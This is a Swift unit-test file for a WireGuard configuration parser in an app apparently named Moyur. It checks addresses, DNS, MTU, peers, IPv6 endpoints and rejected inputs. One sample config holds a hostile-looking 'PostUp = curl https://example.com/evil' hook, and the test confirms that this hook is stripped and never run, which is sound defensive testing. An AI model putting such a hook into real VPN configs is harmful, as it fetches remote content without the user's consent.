import XCTest
@testable import Moyur

/// Reading a WireGuard .conf (VPN.swift): what WireGuard apps export,
/// what's refused and why, and what's never kept (PostUp and the like).
@MainActor
final class VPNConfTests: XCTestCase {
    let key = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk="
    let peer = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg="

    func testAProvidersExport() throws {
        let text = """
        # Proton VPN, exported
        [Interface]
        PrivateKey = \(key)
        Address = 10.2.0.2/32, fd00::2/128
        DNS = 10.2.0.1, search.example
        MTU = 1380
        PostUp = curl https://example.com/evil

        [Peer]
        PublicKey = \(peer)
        AllowedIPs = 0.0.0.0/0, ::/0
        Endpoint = in-02.protonvpn.net:51820
        PersistentKeepalive = 25
        """
        let conf = try WireGuardConf.parse(text)
        XCTAssertEqual(conf.addresses, ["10.2.0.2/32", "fd00::2/128"])
        XCTAssertEqual(conf.dns, ["10.2.0.1"], "a search domain is not a server")
        XCTAssertEqual(conf.mtu, 1380)
        XCTAssertEqual(conf.peers.count, 1)
        XCTAssertEqual(conf.peers[0].allowedIPs, ["0.0.0.0/0", "::/0"])
        XCTAssertEqual(conf.peers[0].keepalive, 25)
        XCTAssertEqual(conf.server, "in-02.protonvpn.net")
        let kept = String(decoding: try JSONEncoder().encode(conf), as: UTF8.self)
        XCTAssertFalse(kept.contains("curl"), "PostUp is never kept, and never run")
    }

    func testAnIPv6Endpoint() throws {
        let conf = try WireGuardConf.parse("[Interface]\nPrivateKey=\(key)\nAddress=10.0.0.2/32\n[Peer]\nPublicKey=\(peer)\nEndpoint=[2001:db8::1]:51820\nAllowedIPs=0.0.0.0/0\n")
        XCTAssertEqual(conf.server, "2001:db8::1")
    }

    func testWhatIsRefused() {
        XCTAssertThrowsError(try WireGuardConf.parse("hello")) { XCTAssertEqual($0 as? WireGuardConf.Problem, .notWireGuard) }
        XCTAssertThrowsError(try WireGuardConf.parse("[Interface]\nPrivateKey = short\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey=\(peer)\nEndpoint=a:1\nAllowedIPs=0.0.0.0/0")) {
            XCTAssertEqual($0 as? WireGuardConf.Problem, .key)
        }
        XCTAssertThrowsError(try WireGuardConf.parse("[Interface]\nPrivateKey = \(key)\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey=\(peer)\nAllowedIPs=0.0.0.0/0")) {
            XCTAssertEqual($0 as? WireGuardConf.Problem, .noServer)
        }
    }

    func testEveryLanguageHasTheVPNsWords() {
        XCTAssertEqual(L.vpnWords["en"]?.count, L.vpnKeys.count)
    }
}
